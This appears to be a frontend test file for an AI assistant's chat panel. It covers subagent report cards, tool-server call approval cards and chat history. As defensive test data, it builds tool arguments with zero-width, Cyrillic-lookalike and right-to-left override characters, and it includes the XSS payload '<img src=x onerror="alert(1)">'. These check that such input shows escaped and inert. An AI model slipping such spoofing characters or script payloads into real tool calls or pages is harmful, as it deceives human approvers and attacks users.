      { claim: 'The order was W1.', verified: false, evidence: [{ branch: 'b1', step: 2, quote: '"id":"W1"', page: '/runs/r1/b1?step=2' }], problem: ids },
    ] } }] };
    await openChat([user(1), tool(2, 'delegate', { tasks: [TASKS.tasks[0]] }, { result: marked })]);
    fireEvent.click(screen.getByRole('button', { name: /^trace-investigator/ }));
    const recurs = screen.getByText('Recurs', { exact: false, selector: 'span[title]' });
    expect(recurs.getAttribute('title')).toMatch(/also in many other steps/);
    // A screen reader hears the hint with the label; the eye sees the word.
    expect(recurs.textContent).toMatch(/^Recurs.*also in many other steps/);
    const shortened = screen.getAllByText('Shortened', { exact: false, selector: 'span[title]' });
    expect(shortened).toHaveLength(2);
    expect(shortened[0].getAttribute('title')).toMatch(/cut to fit/i);
    // Both verified claims still read as verified, with their links.
    expect(screen.getAllByRole('img', { name: 'Verified' })).toHaveLength(2);
    expect(screen.getByRole('link', { name: 'Step 4' }).getAttribute('href')).toBe('/runs/r1/b1?step=4');
    expect(screen.getByRole('link', { name: 'Step 17' })).toBeTruthy();
    expect(screen.getAllByText('Unverified')).toHaveLength(1);
    expect(screen.getByText(`No proof in the record: ${ids}.`)).toBeTruthy();
  });

  it('a quote or claim in right-to-left letters is isolated, so it can’t move the card’s own words', async () => {
    mockApi(BASE);
    const hebrew = `${String.fromCodePoint(0x5e9, 0x5dc, 0x5d5, 0x5dd)} 2`;
    const rtl = { results: [{ agent: 'trace-investigator', state: 'reported', steps: 2, report: { answer: 'a', claims: [
      { claim: hebrew, verified: true, shortened: true, evidence: [{ branch: 'b1', step: 4, quote: hebrew, page: '/runs/r1/b1?step=4', common: true }] },
    ] } }] };
    await openChat([user(1), tool(2, 'delegate', { tasks: [TASKS.tasks[0]] }, { result: rtl })]);
    fireEvent.click(screen.getByRole('button', { name: /^trace-investigator/ }));
    const isolated = [...document.querySelectorAll('bdi')].map((b) => b.textContent);
    expect(isolated).toEqual([hebrew, hebrew]);
  });

  it('evidence from an older shaked, without pages, is plain text', async () => {
    mockApi(BASE);
    const old = { results: [{ agent: 'trace-investigator', state: 'reported', steps: 2, report: { answer: 'a', claims: [
      { claim: 'Step 17 released the batch.', verified: true, evidence: [{ branch: 'b1', step: 17, quote: 'release the batch now' }] },
    ] } }] };
    await openChat([user(1), tool(2, 'delegate', { tasks: [TASKS.tasks[0]] }, { result: old })]);
    expect(screen.getByText('Reported · 1 of 1 claim checked')).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: /^trace-investigator/ }));
    expect(screen.getByText('Step 17')).toBeTruthy();
    expect(screen.queryByRole('link', { name: 'Step 17' })).toBeNull();
  });

  it('a result cut to text, an unknown state and a call refused before any started still draw', async () => {
    mockApi(BASE);
    const cut = tool(2, 'delegate', TASKS, { ...ended, result: '{"results": [{"agent": "tra', subagents: [row('trace-investigator', 'reported'), row('run-comparer', 'paused')] as never });
    const refused = tool(4, 'delegate', { tasks: [{ agent: 'spy', task: 'x' }] }, { state: 'failed', result: 'there is no subagent "spy", so nothing ran.' });
    await openChat([user(1), cut, user(3), refused]);
    expect(screen.getByText('Their reports were too long to show here.')).toBeTruthy();
    expect(screen.getByText('Paused')).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: /Ask spy.*Failed/ }));
    expect(screen.getByText('there is no subagent "spy", so nothing ran.')).toBeTruthy();
  });

  it('after a switch, the plan says what the answer went on with, from the notice’s field and never its words', async () => {
    mockApi(BASE);
    const plan = (id: number): Item => ({ id, kind: 'plan', tier: 'fast', model: 'haiku', read_first: ['run'], router: null, seconds: 0.2 });
    const text = 'The Fast model is having trouble with this (it took more than 8 steps), so the answer goes on with the Standard model, anthropic:sonnet.';
    const old = 'The fast model is having trouble with this, so the answer goes on with the main model, sonnet.';
    await openChat([
      user(1), plan(2), { id: 3, kind: 'notice', text, error: false, retry: false, switched: { tier: 'main', model: 'anthropic:sonnet' } },
      user(4), plan(5), { id: 6, kind: 'notice', text: old, error: false, retry: false },
    ]);
    expect(screen.getByText('Fast · haiku, then Standard · anthropic:sonnet · read first: the run')).toBeTruthy();
    expect(screen.getByText(text)).toBeTruthy();
    expect(screen.getByText('Fast · haiku · read first: the run')).toBeTruthy();
    expect(screen.getByText(old)).toBeTruthy();
  });

  it('the fixture shows them working, reported, unverified and failed', async () => {
    mockApi(BASE);
    const chat = sessions().find((s) => s.id === 'fixture-subagents')!;
    await openChat(chat.items, chat);
    const states = screen.getAllByRole('article').flatMap((a) => within(a).queryAllByRole('listitem').map((li) => li.textContent ?? ''));
    expect(states.some((s) => /Reading|Thinking/.test(s))).toBe(true);
    expect(states.some((s) => /\d of \d claims checked/.test(s))).toBe(true);
    expect(states.some((s) => s.includes('A model call failed'))).toBe(true);
    expect(screen.getByText('Fast · claude-haiku-5-5, then Standard · anthropic:claude-sonnet-5-5 · read first: the run')).toBeTruthy();
    // Its first report marks a quote that recurs and a claim that was shortened, and says why an id alone isn't proof.
    fireEvent.click(screen.getAllByRole('button', { name: /^trace-investigator/ })[0]);
    expect(screen.getAllByText('Recurs', { exact: false, selector: 'span[title]' })).toHaveLength(1);
    expect(screen.getAllByText('Shortened', { exact: false, selector: 'span[title]' })).toHaveLength(2);
    expect(screen.getByText(/No proof in the record: its quotes are only fields with an id/)).toBeTruthy();
  });
});

describe('tool servers', () => {
  // Built at run time, so that no editor turns the escapes into the characters themselves.
  const [ZERO_WIDTH, CYRILLIC_A] = [String.fromCodePoint(0x200b), String.fromCodePoint(0x430)];
  const ARGS = { title: `Batch${ZERO_WIDTH} released e${CYRILLIC_A}rly`, body: `${'A long body. '.repeat(400)}THE END`, labels: ['bug'] };
  /** The arguments as shaked's fact shows them: what isn't plainly readable, escaped. */
  const SHOWN = JSON.stringify(ARGS).replaceAll(ZERO_WIDTH, '\\u200b').replaceAll(CYRILLIC_A, '\\u0430');
  const FACTS = ['Calls the tool create_issue of the tool server github (https://api.example.com/mcp)', `Sends these arguments: ${SHOWN}`];
  const LOST = 'No answer of github’s own came to the call (the stream broke off). Whether the tool did anything is unknown, and it was not called again.';
  const call = (id: number, more: Partial<ToolItem>) =>
    tool(id, 'tools_call', { server: 'github', tool: 'create_issue', arguments: ARGS, id: 'srv-1', version: 3 }, { approval: { access: 'external', facts: FACTS }, ...more });
  const opened = (name: RegExp) => fireEvent.click(screen.getByRole('button', { name }));
  const raw = () => [ZERO_WIDTH, CYRILLIC_A, 'srv-1'].filter((c) => document.body.textContent?.includes(c) || document.body.innerHTML.includes(c));
  const down: Item = { id: 3, kind: 'notice', text: 'The provider is down.', error: true, retry: true };

  it('the card shows the arguments only as shaked’s fact escapes them, whole, and its button says what it does', async () => {
    const calls = mockApi({ ...BASE, [`POST ${S}/s1/decisions`]: {} });
    await openChat([user(1), call(2, { state: 'waiting' })], { running: true });
    const card = within(screen.getByRole('region', { name: 'Call create_issue on github' }));
    expect(card.getByText(FACTS[0])).toBeTruthy();
    const sent = card.getByLabelText('The arguments it sends');
    expect(sent.textContent).toBe(SHOWN);
    expect(sent.textContent).toContain('THE END');
    expect(sent.className).toMatch(/overflow-auto/);
    expect(sent.closest('[dir="ltr"]')).toBeTruthy();
    expect(card.queryByText(/^Sends these arguments: /)).toBeNull();
    expect(raw()).toEqual([]);
    fireEvent.click(card.getByRole('button', { name: 'Send to github' }));
    await waitFor(() => expect(calls.find((c) => c.path.endsWith('/decisions'))?.body).toEqual({ item: 2, allow: true }));
  });

  it('after the decision too, the arguments are drawn only as the fact shows them, never from the input', async () => {
    mockApi(BASE);
    await openChat([
      user(1),
      call(2, { state: 'done', result: { server: 'github', tool: 'create_issue', text: 'Created #12' } }),
      call(3, { state: 'denied' }),
      call(4, { state: 'failed', approval: undefined, result: 'There is no tool server "github".' }),
    ]);
    for (const line of screen.getAllByRole('button', { name: /Call create_issue on github/ })) fireEvent.click(line);
    expect(screen.getAllByLabelText('The arguments it sends').map((b) => b.textContent)).toEqual([SHOWN, SHOWN]);
    expect(screen.getByText('Not shown: shaked gave no checked copy of them for this call.')).toBeTruthy();
    expect(raw()).toEqual([]);
  });

  describe('right-to-left text', () => {
    // Hebrew, built at run time like the escapes above. shaked keeps it readable in the second fact,
    // and escapes it in the third; a direction mark is escaped in both.
    const SHALOM = String.fromCodePoint(0x5e9, 0x5dc, 0x5d5, 0x5dd);
    const NOTE = `${`${SHALOM} 2 `.repeat(400)}END`;
    const READABLE = `{"labels":["bug"],"note":"\\u202e${NOTE}"}`;
    const STRICT = READABLE.replaceAll(SHALOM, '\\u05e9\\u05dc\\u05d5\\u05dd');
    const THIRD = 'The same arguments with every right-to-left letter escaped';
    const facts = [FACTS[0], `Sends these arguments: ${READABLE}`, `${THIRD}: ${STRICT}`];
    const turned = (id: number, more: Partial<ToolItem>) =>
      tool(id, 'tools_call', { server: 'github', tool: 'create_issue', arguments: { note: NOTE }, id: 'srv-1', version: 3 }, { approval: { access: 'external', facts }, ...more });

    it('the card shows the arguments and, under them, the same with every right-to-left letter escaped, both whole', async () => {
      mockApi(BASE);
      await openChat([user(1), turned(2, { state: 'waiting' })], { running: true });
      const card = within(screen.getByRole('region', { name: 'Call create_issue on github' }));
      const [sent, strict] = [card.getByLabelText('The arguments it sends'), card.getByLabelText('The arguments with every right-to-left letter escaped')];
      expect(sent.textContent).toBe(READABLE);
      expect(strict.textContent).toBe(STRICT);
      expect(strict.textContent).not.toContain(SHALOM);
      expect(card.getByRole('heading', { name: THIRD })).toBeTruthy();
      expect(card.getByText(/Right-to-left letters can change the order/)).toBeTruthy();
      expect(card.queryByText(new RegExp(`^${THIRD}: `))).toBeNull();
      // One under the other, in the same kind of box: never cut, each scrolls and is reached by Tab.
      for (const box of [sent, strict]) {
        expect(box.className).toMatch(/overflow-auto/);
        expect(box.className).not.toMatch(/truncate|line-clamp/);
        expect(box.tabIndex).toBe(0);
      }
      expect(sent.compareDocumentPosition(strict) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
    });

    it('each box is isolated left to right, so its letters can’t turn the card’s own words around', async () => {
      mockApi(BASE);
      await openChat([user(1), turned(2, { state: 'waiting' })], { running: true });
      const card = within(screen.getByRole('region', { name: 'Call create_issue on github' }));
      for (const label of ['The arguments it sends', 'The arguments with every right-to-left letter escaped']) {
        const box = card.getByLabelText(label);
        expect(box.getAttribute('dir')).toBe('ltr');
        expect(box.className).toContain('[unicode-bidi:isolate]');
      }
      // The headings and the button are elements of their own, outside any box.
      for (const own of [card.getByRole('heading', { name: 'Sends these arguments' }), card.getByRole('heading', { name: THIRD }), card.getByRole('button', { name: 'Send to github' })]) {
        expect(own.closest('pre, code, [aria-label^="The arguments"]')).toBeNull();
      }
    });

    it('however long, the buttons stay in view, outside what scrolls, and work by keyboard', async () => {
      const calls = mockApi({ ...BASE, [`POST ${S}/s1/decisions`]: {} });
      await openChat([user(1), turned(2, { state: 'waiting' })], { running: true });
      const card = within(screen.getByRole('region', { name: 'Call create_issue on github' }));
      const what = card.getByRole('group', { name: 'What would happen' });
      expect(what.className).toMatch(/overflow-y-auto/);
      const send = card.getByRole('button', { name: 'Send to github' });
      expect(what.contains(send)).toBe(false);
      expect(card.getByRole('button', { name: 'No' })).toBeTruthy();
      expect(send.getAttribute('aria-describedby')).toBeTruthy();
      send.focus();
      expect(document.activeElement).toBe(send);
      fireEvent.click(send);
      await waitFor(() => expect(calls.find((c) => c.path.endsWith('/decisions'))?.body).toEqual({ item: 2, allow: true }));
    });

    it('after the decision, the call’s details show both, the same way', async () => {
      mockApi(BASE);
      await openChat([user(1), turned(2, { state: 'done', result: { server: 'github', tool: 'create_issue', text: 'Created #12' } })]);
      opened(/Call create_issue on github/);
      expect(screen.getByLabelText('The arguments it sends').textContent).toBe(READABLE);
      const strict = screen.getByLabelText('The arguments with every right-to-left letter escaped');
      expect(strict.textContent).toBe(STRICT);
      expect(strict.getAttribute('dir')).toBe('ltr');
    });

    it('a call without the third fact, such as one saved before it, shows the arguments alone', async () => {
      mockApi(BASE);
      await openChat([user(1), call(2, { state: 'waiting' })], { running: true });
      expect(screen.queryByLabelText('The arguments with every right-to-left letter escaped')).toBeNull();
      expect(screen.queryByRole('heading', { name: THIRD })).toBeNull();
    });
  });

  it('a result that ends with a note of left-out fields shows the note', async () => {
    mockApi(BASE);
    const note = '(shaked left out 2 field(s) of this result whose name held a secret value)';
    await openChat([user(1), call(2, { state: 'done', result: { server: 'github', tool: 'create_issue', text: `Created #12\n${note}` } })]);
    opened(/Call create_issue on github/);
    expect(screen.getByLabelText('The answer').textContent).toBe(`Created #12\n${note}`);
  });

  it('a call the server refused with a 4xx is a plain failure with its error, never an unknown outcome', async () => {
    mockApi(BASE);
    const refused = 'github refused the call: the server answered HTTP 422 Unprocessable Entity: {"message":"title is required"}.';
    await openChat([user(1), call(2, { state: 'failed', result: refused }), down]);
    const line = screen.getByRole('button', { name: /Call create_issue on github/ });
    expect(line.textContent).toContain('Failed');
    expect(line.textContent).not.toMatch(/unknown/i);
    fireEvent.click(line);
    expect(screen.getByText(refused)).toBeTruthy();
    expect(screen.queryByText(/Outcome unknown|may have been done/)).toBeNull();
    expect(screen.getByRole('button', { name: 'Try again' })).toBeTruthy();
  });

  it('a card whose arguments can’t be shown offers no Send, only No', async () => {
    mockApi(BASE);
    await openChat([user(1), call(2, { state: 'waiting', approval: { access: 'external', facts: [FACTS[0]] } })], { running: true });
    const card = within(screen.getByRole('region', { name: 'Call create_issue on github' }));
    expect(card.getByText(NO_ARGUMENTS)).toBeTruthy();
    expect(card.queryByRole('button', { name: /^Send/ })).toBeNull();
    expect(card.getByRole('button', { name: 'No' })).toBeTruthy();
  });

  it('a program’s address reads as shaked quotes it', async () => {
    mockApi(BASE);
    const where = 'Calls the tool read_file of the tool server files ("npx" "-y" "@scope/server-files" "/home/me/My notes")';
    const facts = [where, 'Sends these arguments: {"path":"a.md"}'];
    await openChat([user(1), tool(2, 'tools_call', { server: 'files', tool: 'read_file', arguments: { path: 'a.md' } }, { state: 'waiting', approval: { access: 'external', facts } })], { running: true });
    const card = within(screen.getByRole('region', { name: 'Call read_file on files' }));
    expect(card.getByText(where).closest('[dir="ltr"]')).toBeTruthy();
    expect(card.getByLabelText('The arguments it sends').textContent).toBe('{"path":"a.md"}');
  });

  it('results are text, never HTML or images; a tool’s own error says what it said', async () => {
    mockApi(BASE);
    const html = '<img src=x onerror="alert(1)"> <b>bold</b>';
    const found = { tools: [{ server: 'github', tool: 'create_issue', description: html, input: {} }], more: ['list_issues on linear'], problems: [{ server: 'files', error: 'it ended' }] };
    await openChat([
      user(1),
      tool(2, 'tools_find', { query: 'issue' }, { result: found }),
      call(3, { state: 'done', result: { server: 'github', tool: 'create_issue', text: `Created #12 ${html}` } }),
      call(4, { state: 'failed', result: { server: 'github', tool: 'create_issue', text: 'Validation failed: title is empty' } }),
    ]);
    opened(/Looked up tools for “issue”/);
    expect(screen.getByText(html)).toBeTruthy();
    expect(screen.getByText('Also: list_issues on linear')).toBeTruthy();
    expect(screen.getByText('files: it ended')).toBeTruthy();
    const [done, failed] = screen.getAllByRole('button', { name: /Call create_issue on github/ });
    fireEvent.click(done);
    expect(screen.getByLabelText('The answer').textContent).toBe(`Created #12 ${html}`);
    fireEvent.click(failed);
    expect(screen.getByText('Error from github')).toBeTruthy();
    expect(screen.getByLabelText('The error').textContent).toBe('Validation failed: title is empty');
    expect(document.querySelector('img, b')).toBeNull();
  });

  it('a call whose outcome is unknown doesn’t look like a failure, and nothing offers to run it again', async () => {
    mockApi(BASE);
    await openChat([user(1), call(2, { state: 'failed', result: LOST, outcome: 'unknown' }), down]);
    const line = screen.getByRole('button', { name: /Call create_issue on github/ });
    expect(line.textContent).toContain('Outcome unknown');
    expect(line.textContent).not.toContain('Failed');
    fireEvent.click(line);
    expect(screen.getByText('Outcome unknown', { selector: 'h4' })).toBeTruthy();
    expect(screen.getByText(LOST)).toBeTruthy();
    expect(screen.getByText('It may have been done, in full or in part. Check on github before you ask for it again.')).toBeTruthy();
    expect(screen.queryByRole('button', { name: 'Try again' })).toBeNull();
    expect(screen.getByText(/A call’s outcome is unknown, so it isn’t offered again/)).toBeTruthy();
  });

  it('any call shaked marks unknown is unknown, such as one that ran when shaked restarted', async () => {
    mockApi(BASE);
    const cut = 'shaked restarted while this ran: it may still finish, or have done part of its work.';
    await openChat([user(1), tool(2, 'runs_start', { like: 'b1' }, { state: 'stopped', result: cut, outcome: 'unknown' }), down]);
    const line = screen.getByRole('button', { name: /Outcome unknown/ });
    fireEvent.click(line);
    expect(screen.getByText(cut)).toBeTruthy();
    expect(screen.getByText('It may have been done, in full or in part. Check what it did before you ask for it again.')).toBeTruthy();
    expect(screen.queryByRole('button', { name: 'Try again' })).toBeNull();
  });

  it('a call saved before the field shows its text alone: no guess from its words', async () => {
    mockApi(BASE);
    await openChat([user(1), call(2, { state: 'failed', result: LOST }), down]);
    const line = screen.getByRole('button', { name: /Call create_issue on github/ });
    expect(line.textContent).toContain('Failed');
    expect(line.textContent).not.toContain('Outcome unknown');
    fireEvent.click(line);
    expect(screen.getByText(LOST)).toBeTruthy();
    expect(screen.getByRole('button', { name: 'Try again' })).toBeTruthy();
  });

  it('a call that surely failed is a failure, and a failed answer may still be tried again', async () => {
    mockApi(BASE);
    const notice: Item = { id: 3, kind: 'notice', text: 'The provider is down.', error: true, retry: true };
    await openChat([user(1), call(2, { state: 'failed', result: 'Nothing was sent to github: it can’t be reached.' }), notice]);
    expect(screen.getByRole('button', { name: /Call create_issue on github/ }).textContent).toContain('Failed');
    expect(screen.getByRole('button', { name: 'Try again' })).toBeTruthy();
  });

  it('the fixtures draw every state', async () => {
    mockApi(BASE);
    const chat = sessions().find((s) => s.id === 'fixture-servers')!;
    await openChat(chat.items, chat);
    expect(screen.getByText(/Looking up tools of linear/)).toBeTruthy();
    expect(screen.getByRole('button', { name: /Look up tools of jira.*Failed/ })).toBeTruthy();
    expect(document.body.textContent).not.toMatch(/tools_find|tools_call/);
    // The card waits with right-to-left text: readable, and again with each letter escaped.
    const card = within(screen.getByRole('region', { name: 'Call add_labels on github' }));
    expect(card.getByLabelText('The arguments with every right-to-left letter escaped').textContent).toContain('\\u05e2\\u05d3');
    // A refused call is a plain failure; the result's note of left-out fields is in its text.
    fireEvent.click(screen.getByRole('button', { name: /Call add_labels on github.*Failed/ }));
    expect(screen.getByText(/github refused the call: the server answered HTTP 422/)).toBeTruthy();
    fireEvent.click(screen.getByRole('button', { name: /Call search_issues on github/ }));
    expect(screen.getByLabelText('The answer').textContent).toMatch(/shaked left out 1 field\(s\)/);
    // The lookalike hyphen shows escaped, never as itself.
    fireEvent.click(screen.getByRole('button', { name: /Call create_issue on github.*You said no/ }));
    expect(screen.getAllByLabelText('The arguments it sends').some((b) => b.textContent?.includes('found\\u2011by\\u2011shakedown'))).toBe(true);
    expect(document.body.innerHTML).not.toContain('‑');
  });

  it('the fixture of a lost call offers nothing to run it again', async () => {
    mockApi(BASE);
    const lost = sessions().find((s) => s.id === 'fixture-unknown')!;
    await openChat(lost.items, lost);
    expect(screen.getByRole('button', { name: /Outcome unknown/ })).toBeTruthy();
    expect(screen.queryByRole('button', { name: 'Try again' })).toBeNull();
  });
});

describe('history', () => {
  const list = [{ id: 's1', title: 'Refund', updated_at: new Date(Date.now() - 120_000).toISOString() }];

  it('lists chats with when they were, and opens one', async () => {
    mockApi({ ...BASE, [`GET ${S}`]: list });
    await openPanel();
    fireEvent.click(screen.getByRole('button', { name: 'History' }));
    fireEvent.click(await screen.findByRole('button', { name: /Refund.*2 min ago/ }));
    expect(assistant.get()).toMatchObject({ id: 's1', loading: true });
  });

  it('asks before it deletes one', async () => {
    const calls = mockApi({ ...BASE, [`GET ${S}`]: list, [`DELETE ${S}/s1`]: {} });
    await openPanel();
    fireEvent.click(screen.getByRole('button', { name: 'History' }));
    fireEvent.click(await screen.findByRole('button', { name: 'Delete Refund' }));
    expect(document.activeElement).toBe(screen.getByRole('button', { name: 'Keep' }));
    expect(calls.some((c) => c.method === 'DELETE')).toBe(false);
    fireEvent.click(screen.getByRole('button', { name: 'Delete' }));
    await waitFor(() => expect(calls.some((c) => c.method === 'DELETE' && c.path === `${S}/s1`)).toBe(true));
  });
});
